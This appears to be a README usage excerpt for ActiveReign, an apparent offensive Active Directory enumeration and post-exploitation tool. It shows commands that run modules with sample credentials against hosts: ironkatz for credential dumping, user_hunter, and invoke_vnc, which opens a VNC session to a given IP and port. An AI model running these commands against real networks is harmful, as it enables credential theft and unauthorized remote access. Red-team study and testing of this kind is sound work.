### List Modules
List all available modules and any required arguments
```
activereign enum -L
```
### Using Modules
```
activereign enum -u user01 -p Password123 -d demo.local -M ironkatz 10.0.0.1
```

### Using Modules with Arguments

```
activereign enum -u user01 -p Password123 -d demo.local -M user_hunter -o 'PROCESS=ossec-agent.exe` 10.0.0.0/24
```

### Handling Multiple Arguments
```
-M invoke_vnc -o 'IPADDRESS=192.168.1.2,PORT=5901,PASSWORD=TEST123'
```